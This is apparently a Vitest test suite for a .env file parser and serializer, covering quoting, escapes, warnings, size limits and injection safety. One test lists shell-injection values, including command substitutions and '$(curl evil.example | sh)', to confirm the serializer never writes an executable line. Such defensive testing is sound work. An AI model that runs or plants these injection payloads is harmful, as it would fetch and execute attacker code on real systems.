import { describe, expect, it } from "vitest";

import { encodeEnvValue, MAX_ENV_INPUT_BYTES, parseEnvFile, serializeEnvFile } from "@/lib/env-file";
import { MAX_ENV_VARIABLES_PER_ENVIRONMENT } from "@/lib/vault-crypto";

const SENTINEL = "sentinel-value-9b2e";
const values = (text: string) => Object.fromEntries(parseEnvFile(text).entries.map((entry) => [entry.key, entry.value]));

describe("parseEnvFile", () => {
  it("reads plain, exported, commented, and blank lines", () => {
    const result = parseEnvFile([
      "# comment",
      "",
      "A=1",
      "export B=two",
      "   C = spaced   ",
      "D=",
      "  # indented comment",
    ].join("\n"));
    expect(result.entries).toEqual([
      { key: "A", value: "1", line: 3 },
      { key: "B", value: "two", line: 4 },
      { key: "C", value: "spaced", line: 5 },
      { key: "D", value: "", line: 6 },
    ]);
    expect(result.ignored).toEqual([]);
  });

  it("strips a BOM and normalises CRLF and CR line endings", () => {
    expect(values("﻿A=1\r\nB=2\rC=3")).toEqual({ A: "1", B: "2", C: "3" });
  });

  it("decodes only \\n and \\r inside double quotes", () => {
    expect(values('A="one\\ntwo\\rthree\\tfour"')).toEqual({ A: "one\ntwo\rthree\\tfour" });
  });

  it("keeps single-quoted and backtick-quoted values literal", () => {
    expect(values("A='x\\ny $HOME'\nB=`it's \"fine\"`")).toEqual({ A: "x\\ny $HOME", B: "it's \"fine\"" });
  });

  it("reads multi-line quoted values such as PEM keys", () => {
    const text = 'KEY="-----BEGIN-----\nabc\n-----END-----"\nNEXT=1';
    const result = parseEnvFile(text);
    expect(values(text)).toEqual({ KEY: "-----BEGIN-----\nabc\n-----END-----", NEXT: "1" });
    expect(result.entries[1].line).toBe(4);
  });

  it("strips inline comments from unquoted values and warns when # has no space before it", () => {
    const result = parseEnvFile("A=value # comment\nB=abc#def\nC='quoted # kept' # comment");
    expect(values("A=value # comment\nB=abc#def\nC='quoted # kept' # comment")).toEqual({ A: "value", B: "abc", C: "quoted # kept" });
    expect(result.warnings).toEqual([{ line: 2, key: "B", code: "hash-truncated" }]);
  });

  it("does not expand variables but warns about them", () => {
    const result = parseEnvFile("A=$HOME\nB=${USER}\nC=$5");
    expect(values("A=$HOME\nB=${USER}\nC=$5")).toEqual({ A: "$HOME", B: "${USER}", C: "$5" });
    expect(result.warnings.map((warning) => [warning.key, warning.code])).toEqual([
      ["A", "dollar-expansion"],
      ["B", "dollar-expansion"],
    ]);
  });

  it("does not close a double-quoted value at an escaped quote", () => {
    expect(values('A="say \\"hi\\""')).toEqual({ A: 'say \\"hi\\"' });
    expect(parseEnvFile('A="say \\"hi\\""').warnings.map((warning) => warning.code)).toContain("escape-semantics-differ");
  });

  it("warns about invisible characters and multi-line values that look like assignments", () => {
    const result = parseEnvFile('A="x​y"\nB="first\nC=second"');
    expect(result.warnings.map((warning) => [warning.key, warning.code])).toEqual([
      ["A", "invisible-characters"],
      ["B", "suspicious-multiline"],
    ]);
  });

  it.each([
    ["KEY: value", "expected-equals"],
    ["KEY", "expected-equals"],
    ["1KEY=x", "invalid-key"],
    ["=x", "invalid-key"],
    ["KEY='x' trailing", "trailing-text"],
    [`KEY=${SENTINEL}\u0007`, "control-character"],
  ] as const)("ignores %j as %s, reporting only the line number", (line, reason) => {
    const result = parseEnvFile(`OK=1\n${line}`);
    expect(result.entries.map((entry) => entry.key)).toEqual(["OK"]);
    expect(result.ignored).toEqual([{ line: 2, reason }]);
    expect(JSON.stringify(result)).not.toContain(SENTINEL);
  });

  it("recovers after an unterminated quote instead of swallowing the rest of the file", () => {
    const result = parseEnvFile(`A="${SENTINEL}\nB=2\nC=3`);
    expect(result.ignored).toEqual([{ line: 1, reason: "unterminated-quote" }]);
    expect(values(`A="${SENTINEL}\nB=2\nC=3`)).toEqual({ B: "2", C: "3" });
    expect(JSON.stringify(result)).not.toContain(SENTINEL);
  });

  it("rejects over-long values", () => {
    const result = parseEnvFile(`A=${"x".repeat(70_000)}`);
    expect(result.ignored).toEqual([{ line: 1, reason: "value-too-long" }]);
  });

  it("keeps the first position and the last value of duplicate keys", () => {
    const result = parseEnvFile("A=1\nB=2\nA=3#x\nA=4");
    expect(result.entries).toEqual([{ key: "A", value: "4", line: 4 }, { key: "B", value: "2", line: 2 }]);
    expect(result.duplicates).toEqual([{ key: "A", lines: [1, 3, 4] }]);
    // The hash warning belonged to line 3, which was not imported.
    expect(result.warnings).toEqual([]);
  });

  it("counts variables beyond the per-environment limit", () => {
    const text = Array.from({ length: MAX_ENV_VARIABLES_PER_ENVIRONMENT + 3 }, (_, index) => `K${index}=v`).join("\n");
    const result = parseEnvFile(text);
    expect(result.entries).toHaveLength(MAX_ENV_VARIABLES_PER_ENVIRONMENT);
    expect(result.overflow).toBe(3);
  });

  it("refuses input over the size limit", () => {
    expect(() => parseEnvFile("A=".padEnd(MAX_ENV_INPUT_BYTES + 1, "x"))).toThrow(RangeError);
  });

  it.each([
    ["many unterminated double quotes", 'A="\n'.repeat(30_000)],
    ["many unterminated single quotes", "A='x\n".repeat(25_000)],
    ["one huge unterminated quote", `A="${"x\\\"".repeat(40_000)}`],
    ["many escaped quotes", `A="${"\\\"".repeat(60_000)}"`],
    ["many lines of spaces", " \t".repeat(60_000)],
    ["many equals signs", "A=" + "=".repeat(120_000)],
  ])("parses adversarial input (%s) in linear time", (_label, text) => {
    const input = text.slice(0, MAX_ENV_INPUT_BYTES);
    const started = performance.now();
    parseEnvFile(input);
    // A quadratic scan of 128 KiB takes seconds; the generous bound keeps
    // this stable when the whole suite runs in parallel on a busy machine.
    expect(performance.now() - started).toBeLessThan(1_000);
  });
});

describe("serializeEnvFile", () => {
  it("writes LF line endings, a final newline, and no comments", () => {
    const { text, skipped } = serializeEnvFile([{ key: "A", value: "1" }, { key: "B", value: "" }]);
    expect(text).toBe("A=1\nB=\n");
    expect(skipped).toEqual([]);
    expect(serializeEnvFile([]).text).toBe("");
  });

  it.each([
    ["", ""],
    ["simple_value-1.2:3/4@5%6+7=8,9", "simple_value-1.2:3/4@5%6+7=8,9"],
    ["has space", "'has space'"],
    ["$HOME and `cmd`", "'$HOME and `cmd`'"],
    ["say \"hi\"", "'say \"hi\"'"],
    ["it's", "\"it's\""],
    ["line1\nline2", "\"line1\\nline2\""],
    ["crlf\r\nend", "\"crlf\\r\\nend\""],
    ["line\n$HOME", "'line\n$HOME'"],
  ])("encodes %j as %s", (value, expected) => {
    expect(encodeEnvValue(value)).toBe(expected);
  });

  it.each([
    ["single quote and dollar", "it's $HOME"],
    ["single quote and backslash", "it's \\ here"],
    ["single quote and backtick", "it's `id`"],
    ["CR and dollar", "a\r$b"],
    ["trailing backslash and quote", "x\"\\"],
    ["single quote across lines with dollar", "it's\n$HOME"],
  ])("skips a value it cannot write safely: %s", (_label, value) => {
    expect(encodeEnvValue(value)).toBeNull();
    const result = serializeEnvFile([{ key: "OK", value: "1" }, { key: "HARD", value }]);
    expect(result.skipped).toEqual(["HARD"]);
    expect(result.text).toBe("OK=1\n");
  });

  it("skips invalid keys and forbidden control characters", () => {
    const result = serializeEnvFile([
      { key: "BAD KEY", value: "x" },
      { key: "ESC", value: "\u001b[2J" },
    ]);
    expect(result.skipped).toEqual(["BAD KEY", "ESC"]);
    expect(result.text).toBe("");
  });

  it("skips stored keys a shell would run as a command", () => {
    const result = serializeEnvFile([
      { key: "next.public", value: "x" },
      { key: "DB-URL", value: "postgres://h/db" },
      { key: "_OK_1", value: "y" },
    ]);
    expect(result.skipped).toEqual(["next.public", "DB-URL"]);
    expect(result.text).toBe("_OK_1=y\n");
  });

  it("lists keys whose values contain $NAME", () => {
    expect(serializeEnvFile([{ key: "A", value: "$HOME" }, { key: "B", value: "5$" }]).expandable).toEqual(["A"]);
  });

  it("never writes a line that runs a command when sourced by a shell", () => {
    const injections = [
      "$(id)", "`id`", "'; id; '", "\"; id; \"", "a\nB=c", "x Y=z", "a\rB=c", "\\", "\\\\", "'", "\"",
      "${PATH}", "$(curl evil.example | sh)", "a'b\"c", "\\'", "\\\"", "x\\", "it's\n`id`",
    ];
    const { text, skipped } = serializeEnvFile(injections.map((value, index) => ({ key: `K${index}`, value })));
    for (const line of text.split("\n").filter(Boolean)) {
      if (line.includes("=\"")) {
        // Double quotes never contain $, a backtick, or a backslash other than \n / \r escapes.
        const body = line.slice(line.indexOf("=\"") + 2, -1);
        expect(body.replace(/\\[nr]/g, "")).not.toMatch(/[$`\\"]/);
      }
      expect(line).not.toMatch(/=`/);
    }
    const parsed = parseEnvFile(text);
    expect(parsed.ignored).toEqual([]);
    const written = injections.filter((_, index) => !skipped.includes(`K${index}`));
    expect(parsed.entries.map((entry) => entry.value)).toEqual(written);
  });

  it("round-trips everything it writes through its own parser", () => {
    const variables = [
      { key: "PEM", value: "-----BEGIN PRIVATE-----\nabc\n-----END-----\n" },
      { key: "URL", value: "postgres://user:p@ss@host:5432/db?ssl=true" },
      { key: "JSON", value: "{\"a\":1}" },
      { key: "SPACES", value: "  padded  " },
      { key: "HASH", value: "abc#def # x" },
      { key: "UNICODE", value: "ünïcödé ✓" },
    ];
    const { text, skipped } = serializeEnvFile(variables);
    expect(skipped).toEqual([]);
    expect(parseEnvFile(text).entries.map(({ key, value }) => ({ key, value }))).toEqual(variables);
  });
});
